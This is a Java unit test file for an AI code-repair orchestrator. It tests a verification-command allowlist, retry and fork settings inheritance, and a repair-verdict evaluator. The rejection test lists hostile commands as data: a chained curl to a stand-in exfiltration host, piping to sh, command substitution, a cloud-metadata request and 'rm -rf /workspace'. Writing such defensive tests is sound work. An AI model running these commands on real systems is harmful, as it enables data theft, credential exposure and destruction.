package com.patchcraft.runtime.orchestrator.domain;

import com.patchcraft.runtime.common.contract.EventType;
import com.patchcraft.runtime.common.contract.PolicyConfig;
import com.patchcraft.runtime.common.contract.RepairVerdict;
import com.patchcraft.runtime.common.contract.VerificationConfig;
import com.patchcraft.runtime.orchestrator.entity.AgentTaskEntity;
import com.patchcraft.runtime.orchestrator.entity.TaskArtifactEntity;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.List;
import java.util.Map;
import java.util.Optional;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Pure domain unit tests covering:
 * - P0 #4: VerificationConfig safe-command allowlist and shell-injection rejection
 * - P0 #2 / F22: SubmitTaskCommand inheritance for manual retry, auto-retry, and fork
 * - P0 #3 / F25-F26: RepairVerdictEvaluator authoritative evidence validation
 */
class SubmitTaskCommandAndPolicyTest {

    @ParameterizedTest
    @ValueSource(strings = {
            "pytest -q",
            "pytest -q tests/test_core.py",
            "python -B -m pytest -q",
            "\"C:\\Python313\\python.exe\" -m pytest -q",
            "javac -d out src/Order.java && java -cp out OrderCancelTest",
            "mvn -q test -Dtest=RepairReviewIntegrationTest",
            "gradle test --tests OrderServiceTest",
            "go test ./..."
    })
    void validManagedVerificationCommandsAreAccepted(String cmd) {
        assertThat(VerificationConfig.validateCommand("verifyCommand", cmd)).isEqualTo(cmd.trim());
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "pytest -q; curl http://evil.example/exfil",
            "pytest -q | sh",
            "pytest -q || echo ok",
            "pytest -q $(whoami)",
            "pytest -q `id`",
            "bash -c \"pytest -q\"",
            "python -c \"import urllib.request\"",
            "curl http://169.254.169.254/latest/meta-data/",
            "rm -rf /workspace",
            "pytest -q && unknown_binary --flag"
    })
    void unsafeOrUnlistedVerificationCommandsAreRejected(String badCmd) {
        assertThatThrownBy(() -> VerificationConfig.validateCommand("verifyCommand", badCmd))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    void retryAutoRetryAndForkPreserveAllExecutionAndVerificationSettings() {
        AgentTaskEntity orig = new AgentTaskEntity();
        orig.setTaskId("task_orig_001");
        orig.setTenantId("tenant-commerce");
        orig.setRepoUrl("local://order-service");
        orig.setProblemStatement("Fix duplicate order cancel");
        orig.setTokenBudget(75_000L);
        orig.setLlmBaseUrl("http://127.0.0.1:8080/v1");
        orig.setRequestedModel("deepseek-reasoner");
        orig.setPolicyJson("{\"blocked_commands\":[\"rm -rf\"]}");
        orig.setCallbackUrl("https://hooks.example.com/craft");
        orig.setPriority(2);
        orig.setTagsCsv(",java17,order,");
        orig.setMaxRetries(2);
        orig.setTimeoutSeconds(600);
        orig.setBaseCommit("91b18be6bc8c80c2a32c3645ad72a079db20547c");
        orig.setVerificationMode("STRICT_TESTS");
        orig.setVerifyCommand("javac -d out src/A.java && java -cp out SequentialTest");
        orig.setRegressionCommand("java -cp out ConcurrencyTest");

        PolicyConfig policy = new PolicyConfig(List.of("rm -rf"), List.of("git push"), List.of(".env"));

        SubmitTaskCommand manual = SubmitTaskCommand.forManualRetry(orig, policy, null, "Also check rollback");
        assertThat(manual.baseCommit()).isEqualTo(orig.getBaseCommit());
        assertThat(manual.verification().mode()).isEqualTo("STRICT_TESTS");
        assertThat(manual.verification().verifyCommand()).isEqualTo(orig.getVerifyCommand());
        assertThat(manual.verification().regressionCommand()).isEqualTo(orig.getRegressionCommand());
        assertThat(manual.primaryModel()).isEqualTo("deepseek-reasoner");
        assertThat(manual.llmProxyBaseUrl()).isEqualTo("http://127.0.0.1:8080/v1");
        assertThat(manual.policy()).isEqualTo(policy);
        assertThat(manual.tags()).contains("java17", "order", "retry");
        assertThat(manual.problemStatement()).contains("[Retry Guidance] Also check rollback");

        SubmitTaskCommand auto = SubmitTaskCommand.forAutoRetry(orig, policy);
        assertThat(auto.baseCommit()).isEqualTo(orig.getBaseCommit());
        assertThat(auto.verification().mode()).isEqualTo("STRICT_TESTS");
        assertThat(auto.verification().verifyCommand()).isEqualTo(orig.getVerifyCommand());
        assertThat(auto.verification().regressionCommand()).isEqualTo(orig.getRegressionCommand());
        assertThat(auto.primaryModel()).isEqualTo("deepseek-reasoner");
        assertThat(auto.llmProxyBaseUrl()).isEqualTo("http://127.0.0.1:8080/v1");
        assertThat(auto.policy()).isEqualTo(policy);
        assertThat(auto.queueIfPoolFull()).isTrue();
        assertThat(auto.tags()).contains("auto-retry");

        AgentTaskEntity forked = new AgentTaskEntity();
        SubmitTaskCommand.copyInheritedConfigForFork(orig, forked, "deepseek-reasoner", "http://127.0.0.1:8080/v1");
        assertThat(forked.getBaseCommit()).isEqualTo(orig.getBaseCommit());
        assertThat(forked.getVerificationMode()).isEqualTo("STRICT_TESTS");
        assertThat(forked.getVerifyCommand()).isEqualTo(orig.getVerifyCommand());
        assertThat(forked.getRegressionCommand()).isEqualTo(orig.getRegressionCommand());
        assertThat(forked.getRequestedModel()).isEqualTo("deepseek-reasoner");
        assertThat(forked.getPolicyJson()).isEqualTo(orig.getPolicyJson());
        assertThat(forked.getMaxRetries()).isEqualTo(2);
        assertThat(forked.getTimeoutSeconds()).isEqualTo(600);
    }

    @Test
    void evaluatorRejectsBaselineAlreadyPassingEnvErrorsAndMissingMandatoryRegression() {
        TaskArtifactEntity patch = new TaskArtifactEntity();
        patch.setArtifactType("PATCH");
        patch.setContentText("diff --git a/a.py b/a.py\n+x=1\n");
        patch.setSha256Checksum("sha_v1");
        patch.setVerified(true);

        // F25a: Non-empty patch with pre_test_exit_code=0 -> NOT verified!
        TaskArtifactEntity prePassReport = report(
                "{\"patch_sha256\":\"sha_v1\",\"verified\":true,\"pre_test_exit_code\":0,\"post_test_exit_code\":0}", true);
        var d1 = RepairVerdictEvaluator.evaluate(
                "STRICT_TESTS", null, Optional.of(patch), Optional.of(prePassReport), EventType.TASK_FINISHED, Map.of());
        assertThat(d1.verdict()).isEqualTo(RepairVerdict.VERIFICATION_FAILED);
        assertThat(d1.reason()).contains("exited 0 before applying patch");

        // F25b: Baseline timeout (124) -> NOT verified!
        TaskArtifactEntity timeoutReport = report(
                "{\"patch_sha256\":\"sha_v1\",\"verified\":true,\"pre_test_exit_code\":124,\"post_test_exit_code\":0}", true);
        var d2 = RepairVerdictEvaluator.evaluate(
                "STRICT_TESTS", null, Optional.of(patch), Optional.of(timeoutReport), EventType.TASK_FINISHED, Map.of());
        assertThat(d2.verdict()).isEqualTo(RepairVerdict.VERIFICATION_FAILED);
        assertThat(d2.reason()).contains("124");

        // F26a: Non-empty patch with required regressionCommand but missing regression_exit_code -> NOT verified!
        TaskArtifactEntity missingRegrReport = report(
                "{\"patch_sha256\":\"sha_v1\",\"verified\":true,\"pre_test_exit_code\":1,\"post_test_exit_code\":0}", true);
        var d3 = RepairVerdictEvaluator.evaluate(
                "STRICT_TESTS", "java ConcurrencyTest", Optional.of(patch), Optional.of(missingRegrReport), EventType.TASK_FINISHED, Map.of());
        assertThat(d3.verdict()).isEqualTo(RepairVerdict.VERIFICATION_FAILED);
        assertThat(d3.reason()).contains("regressionCommand");

        // F26b: Empty patch ALREADY_RESOLVED with required regressionCommand but regression_exit_code=1 -> NOT ALREADY_RESOLVED!
        TaskArtifactEntity failedRegrEmpty = report(
                "{\"verified\":true,\"already_resolved\":true,\"pre_test_exit_code\":0,\"regression_exit_code\":1}", true);
        var d4 = RepairVerdictEvaluator.evaluate(
                "STRICT_TESTS", "java ConcurrencyTest", Optional.empty(), Optional.of(failedRegrEmpty),
                EventType.TASK_FINISHED, Map.of("repair_verdict", "ALREADY_RESOLVED"));
        assertThat(d4.verdict()).isEqualTo(RepairVerdict.VERIFICATION_FAILED);
        assertThat(d4.reason()).contains("Regression test suite failed");

        // Valid full fix with pre=1, post=0, regression=0 -> VERIFIED!
        TaskArtifactEntity validReport = report(
                "{\"patch_sha256\":\"sha_v1\",\"verified\":true,\"baseline_reproduced\":true,\"outcome_category\":\"VERIFIED_FIX\","
                        + "\"pre_test_exit_code\":1,\"post_test_exit_code\":0,\"regression_exit_code\":0}", true);
        var d5 = RepairVerdictEvaluator.evaluate(
                "STRICT_TESTS", "java ConcurrencyTest", Optional.of(patch), Optional.of(validReport), EventType.TASK_FINISHED, Map.of());
        assertThat(d5.verdict()).isEqualTo(RepairVerdict.VERIFIED);
    }

    private static TaskArtifactEntity report(String json, boolean verified) {
        TaskArtifactEntity e = new TaskArtifactEntity();
        e.setArtifactType("VERIFICATION_REPORT");
        e.setContentText(json);
        e.setVerified(verified);
        return e;
    }
}
